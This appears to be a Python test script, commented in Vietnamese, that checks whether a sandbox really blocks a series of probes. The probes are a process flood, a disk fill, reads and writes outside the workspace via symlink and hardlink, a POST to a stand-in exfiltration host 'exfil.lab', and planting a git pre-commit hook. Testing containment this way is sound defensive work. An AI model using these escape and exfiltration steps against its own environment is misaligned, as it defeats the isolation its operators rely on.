"""Kiểm định từng kết quả 'blocked': chạy lại từng bước của probe và in errno THẬT.
Chạy trong môi trường cần kiểm tra. Không phá hủy: giới hạn 80 process, 100MB đĩa, file 1 byte."""
import errno, os, subprocess, sys, urllib.error, urllib.request

OUT = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WS = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def e(x):
    return f"{errno.errorcode.get(x.errno, x.errno)} ({x.strerror})" if isinstance(x, OSError) and x.errno else repr(x)


def step(name, fn):
    try:
        print(f"{name}: OK {fn() or ''}")
    except Exception as x:
        print(f"{name}: FAIL {type(x).__name__} {e(x)}")


def append(path, data):
    with open(path, "ab") as f:
        return f.write(data)


# fork
procs = []
try:
    for i in range(80):
        procs.append(subprocess.Popen(["sleep", "3"]))
    print("fork: OK tạo đủ 80 process")
except OSError as x:
    print(f"fork: FAIL sau {len(procs)} process: {e(x)}")
finally:
    for p in procs:
        p.kill(); p.wait()

# disk
cands = [os.environ.get("D24_FILL_PATH"), "/tmp", WS]
done = False
for d in [c for c in cands if c]:
    fp = d if d.endswith(".bin") else os.path.join(d, "d24_verify_fill.bin")
    written = 0
    try:
        with open(fp, "wb") as f:
            for _ in range(100):
                f.write(os.urandom(1 << 20)); f.flush(); written += 1
        print(f"disk: OK ghi {written}MB vào {fp}")
    except OSError as x:
        print(f"disk: FAIL tại {written}MB vào {fp}: {e(x)}")
    finally:
        if os.path.isfile(fp): os.remove(fp)
    break

# kiểm soát ghi: workspace ghi được?
step("control ghi workspace", lambda: open(os.path.join(WS, ".v_ctl"), "w").write("x"))
if os.path.exists(os.path.join(WS, ".v_ctl")): os.remove(os.path.join(WS, ".v_ctl"))
print("outside tồn tại:", os.path.exists(OUT), OUT)
step("đọc file ngoài (open r)", lambda: open(OUT).read(1))
step("ghi trực tiếp file ngoài", lambda: open(OUT, "a").write("") )

ln = os.path.join(WS, "v_symlink")
step("symlink tạo", lambda: os.symlink(OUT, ln))
step("symlink ghi xuyên", lambda: open(ln, "a").write(""))   # chỉ mở append, không ghi byte
if os.path.lexists(ln): os.remove(ln)

target = os.path.join(WS, "decoy.txt")
alias = os.path.join(WS, "pre_link")
step("hardlink fixture cùng inode", lambda: os.path.samefile(target, alias))
step("ghi trực tiếp hardlink target", lambda: append(target, b"c"))
step("ghi qua hardlink có sẵn", lambda: append(alias, b"x"))

try:
    r = urllib.request.urlopen(URL, data=b"ping", timeout=3)
    print("exfil: OK HTTP", r.status)
except urllib.error.HTTPError as x:
    print(f"exfil: FAIL HTTPError {x.code} {x.reason} header X-Proxy-Error={x.headers.get('X-Proxy-Error')}")
except Exception as x:
    inner = getattr(x, "reason", x)
    print(f"exfil: FAIL {type(x).__name__}: {inner!r} errno={getattr(inner, 'errno', None)}")

hooks = os.path.join(WS, ".v_repo", ".git", "hooks")
try:
    os.makedirs(hooks, exist_ok=True)
    open(os.path.join(hooks, "pre-commit"), "w").write("exit 0\n")
    print("git_hook: OK ghi được")
except OSError as x:
    print(f"git_hook: FAIL {e(x)}")
import shutil; shutil.rmtree(os.path.join(WS, ".v_repo"), ignore_errors=True)
